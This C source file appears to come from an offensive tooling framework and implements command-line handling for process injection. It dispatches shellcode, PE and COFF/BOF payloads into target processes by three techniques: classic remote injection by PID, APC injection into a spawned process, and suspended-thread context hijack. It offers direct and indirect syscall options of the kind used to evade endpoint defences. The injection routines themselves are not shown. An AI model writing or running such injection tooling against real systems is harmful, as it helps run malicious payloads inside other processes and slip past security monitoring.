#include <sindri.h>
#include <unified/backend.h>
#include <unified/cli.h>
#include <unified/commands.h>
#include <unified/print.h>

typedef enum {
    INJECT_KIND_CLASSIC,
    INJECT_KIND_APC,
    INJECT_KIND_HIJACK,
} inject_kind_t;

static const char *inject_kind_name(inject_kind_t kind) {
    switch (kind) {
    case INJECT_KIND_CLASSIC:
        return "classic";
    case INJECT_KIND_APC:
        return "apc";
    case INJECT_KIND_HIJACK:
        return "hijack";
    }
    return "unknown";
}

static void print_inject_usage(const char *prog, inject_kind_t kind) {
    if (kind == INJECT_KIND_CLASSIC) {
        usage_header(prog, "inject", "classic", "<mode> -f <payload_path> -p <target_pid> [options]");
    } else {
        usage_header(prog, "inject", inject_kind_name(kind), "<mode> -f <payload_path> -t <target_image_path> [options]");
    }

    poc_fprintf("\nModes:\n");
    usage_mode("shell", "Inject raw shellcode");
    usage_mode("pe", "Inject PE (DLL or EXE)");
    usage_mode("coff", "Inject COFF (.obj)");
    poc_fprintf("\nOptions:\n");
    usage_opt("-f", "<path>", "Path to the payload.");
    if (kind == INJECT_KIND_CLASSIC) {
        usage_opt("-p", "<pid>", "Process ID of the remote target process.");
    } else {
        usage_opt("-t", "<path>", "Path to the executable to spawn as the target.");
    }
    usage_opt("-e", "<name>", "[COFF] Name of the entry point function (default: 'go').");
    usage_opt("-a", "<args>", "[COFF] Arguments string to pass to the BOF.");
    usage_backend_flags();
    usage_syscall_flags();

    if (kind == INJECT_KIND_APC) {
        poc_fprintf("\nDefaults: --sys backend, direct invoker, scan resolver with sort fallback, syscall cache off.\n");
    } else {
        poc_fprintf("\nDefaults: --nt backend, indirect invoker, scan resolver with sort fallback, syscall cache off.\n");
    }
    if (kind == INJECT_KIND_HIJACK) {
        poc_fprintf("\nThe target is spawned suspended and its initial thread's context is hijacked:\n"
                    "  get context -> rewrite RIP/RSP -> set context -> resume.\n");
    }
}

static int run_inject_command(inject_kind_t kind, int argc, char *argv[], const char *prog) {
    if (argc < 1) {
        print_inject_usage(prog, kind);
        return SND_STATUS_MISSING_COMMAND_LINE_ARGS;
    }

    const char *mode = argv[0];
    if (poc_strcmp(mode, "-h") == 0 || poc_strcmp(mode, "--help") == 0) {
        print_inject_usage(prog, kind);
        return SND_SUCCESS;
    }

    const char     *file_path = NULL, *entry_name = "go";
    DWORD           target_pid = 0;
    wchar_t         wide_target_path[SND_MAX_PATH] = {0};
    const wchar_t  *target_image_path = NULL;
    char           *bof_args          = NULL;
    int             bof_arg_len       = 0;
    api_backend_t   backend           = (kind == INJECT_KIND_APC) ? API_SYS : API_NT;
    syscall_style_t scfg              = {
                     .invoke       = (kind == INJECT_KIND_APC) ? INVOKE_DIRECT : INVOKE_INDIRECT,
                     .resolve_scan = 0,
                     .resolve_sort = 0,
    };

    for (int i = 1; i < argc; i++) {
        const char *a = argv[i];
        if (poc_strcmp(a, "-f") == 0) {
            if (require_arg(argc, i, "-f")) {
                print_inject_usage(prog, kind);
                return SND_STATUS_MISSING_COMMAND_LINE_ARGS;
            }
            file_path = argv[++i];
            continue;
        }
        if (kind == INJECT_KIND_CLASSIC && poc_strcmp(a, "-p") == 0) {
            if (require_arg(argc, i, "-p")) {
                print_inject_usage(prog, kind);
                return SND_STATUS_MISSING_COMMAND_LINE_ARGS;
            }
            const char   *pid_str = argv[++i];
            char         *end     = NULL;
            unsigned long parsed  = poc_strtoul(pid_str, &end, 0);
            if (!end || end == pid_str || *end != '\0' || parsed == 0 || parsed > SND_MAX_DWORD) {
                log_err("Invalid PID: %s", pid_str);
                print_inject_usage(prog, kind);
                return SND_STATUS_INVALID_COMMAND_LINE_ARG;
            }
            target_pid = (DWORD)parsed;
            continue;
        }
        if (kind != INJECT_KIND_CLASSIC && poc_strcmp(a, "-t") == 0) {
            if (require_arg(argc, i, "-t")) {
                print_inject_usage(prog, kind);
                return SND_STATUS_MISSING_COMMAND_LINE_ARGS;
            }
            const char *raw_target = argv[++i];
            if (poc_strlen(raw_target) >= SND_MAX_PATH || raw_target[0] == '\0') {
                log_err("Target path is empty or exceeds SND_MAX_PATH.");
                return SND_STATUS_FILE_INVALID_PATH;
            }
            snd_ascii_to_wide(wide_target_path, SND_MAX_PATH, raw_target, SND_MAX_PATH - 1);
            target_image_path = wide_target_path;
            continue;
        }
        if (poc_strcmp(a, "-e") == 0) {
            if (require_arg(argc, i, "-e")) {
                print_inject_usage(prog, kind);
                return SND_STATUS_MISSING_COMMAND_LINE_ARGS;
            }
            entry_name = argv[++i];
            continue;
        }
        if (poc_strcmp(a, "-a") == 0) {
            snd_status_t parse_status = parse_bof_arg(argc, argv, &i, &bof_args, &bof_arg_len);
            if (SND_FAILED(parse_status)) {
                print_inject_usage(prog, kind);
                return parse_status.code;
            }
            continue;
        }
        if (!parse_backend(argc, argv, &i, &backend))
            continue;
        if (!parse_syscall_style(argc, argv, &i, &scfg))
            continue;

        log_err("Unknown argument: %s", a);
        print_inject_usage(prog, kind);
        return SND_STATUS_INVALID_COMMAND_LINE_ARG;
    }

    if (kind == INJECT_KIND_CLASSIC && (!file_path || !target_pid)) {
        log_err("Both -f and -p are required.");
        print_inject_usage(prog, kind);
        return SND_STATUS_MISSING_COMMAND_LINE_ARGS;
    }
    if (kind != INJECT_KIND_CLASSIC && (!file_path || !target_image_path)) {
        log_err("Both -f and -t are required.");
        print_inject_usage(prog, kind);
        return SND_STATUS_MISSING_COMMAND_LINE_ARGS;
    }

    snd_status_t       st       = SND_OK;
    snd_buffer_t       file_buf = {0};
    snd_ldr_pe_ctx_t   ldr_pe   = {0};
    snd_ldr_coff_ctx_t ldr_coff = {0};
    snd_inj_ctx_t      inj      = {0};
    unified_backend_t  be       = {0};

    st = unified_backend_init(backend, &scfg, &be);
    if (SND_FAILED(st))
        goto cleanup;

    log_ok("%s backend active.", unified_backend_name(backend));

    log_info("Loading payload: %s", file_path);
    st = unified_file_load(&be, file_path, &file_buf);
    if (SND_FAILED(st))
        goto cleanup;

    inj.proc_api = be.proc_api;
    if (kind == INJECT_KIND_CLASSIC) {
        inj.target_pid = target_pid;
    } else {
        inj.target_image_path = target_image_path;
        inj.thread_api        = be.thread_api;
        if (kind == INJECT_KIND_HIJACK) {
            inj.return_policy = SND_INJ_RETURN_GRACEFUL;
        }
    }

    if (poc_strcmp(mode, "shell") == 0) {
        inj.payload = &file_buf;
        log_info("Firing %s shellcode injection chain...", inject_kind_name(kind));
        if (kind == INJECT_KIND_CLASSIC) {
            st = snd_inj_classic_shell(&inj);
        } else if (kind == INJECT_KIND_APC) {
            st = snd_inj_apc_shell(&inj);
        } else {
            st = snd_inj_hijack_shell(&inj);
        }
    } else if (poc_strcmp(mode, "pe") == 0) {
        ldr_pe.mem_api    = be.mem_api;
        ldr_pe.mod_api    = be.mod_api;
        ldr_pe.raw_source = &file_buf;
        log_info("Firing %s PE injection chain...", inject_kind_name(kind));
        if (kind == INJECT_KIND_CLASSIC) {
            st = snd_inj_classic_pe(&ldr_pe, &inj);
        } else if (kind == INJECT_KIND_APC) {
            st = snd_inj_apc_pe(&ldr_pe, &inj);
        } else {
            st = snd_inj_hijack_pe(&ldr_pe, &inj);
        }
    } else if (poc_strcmp(mode, "coff") == 0) {
        ldr_coff.mem_api    = be.mem_api;
        ldr_coff.mod_api    = be.mod_api;
        ldr_coff.raw_source = &file_buf;
        log_info("Firing %s COFF injection chain...", inject_kind_name(kind));
        if (kind == INJECT_KIND_CLASSIC) {
            st = snd_inj_classic_coff(&ldr_coff, &inj, entry_name, bof_args, bof_arg_len);
        } else if (kind == INJECT_KIND_APC) {
            st = snd_inj_apc_coff(&ldr_coff, &inj, entry_name, bof_args, bof_arg_len);
        } else {
            st = snd_inj_hijack_coff(&ldr_coff, &inj, entry_name, bof_args, bof_arg_len);
        }
    } else {
        log_err("Unknown mode: %s. Use shell, pe, or coff.", mode);
        st = SND_ERR(SND_STATUS_INVALID_COMMAND_LINE_ARG);
    }

    if (SND_SUCCEEDED(st))
        log_ok("%s chain completed successfully!", inject_kind_name(kind));

cleanup:
    snd_inj_cleanup(&inj);
    snd_ldr_pe_free_mapped_image(&ldr_pe);
    snd_ldr_coff_free_mapped_image(&ldr_coff);
    snd_buffer_free(&file_buf);

    if (SND_FAILED(st)) {
        snd_status_print(st);
        return st.code;
    }
    return SND_SUCCESS;
}

int cmd_inject_classic(int argc, char *argv[], const char *prog) {
    return run_inject_command(INJECT_KIND_CLASSIC, argc, argv, prog);
}

int cmd_inject_apc(int argc, char *argv[], const char *prog) {
    return run_inject_command(INJECT_KIND_APC, argc, argv, prog);
}

int cmd_inject_hijack(int argc, char *argv[], const char *prog) {
    return run_inject_command(INJECT_KIND_HIJACK, argc, argv, prog);
}
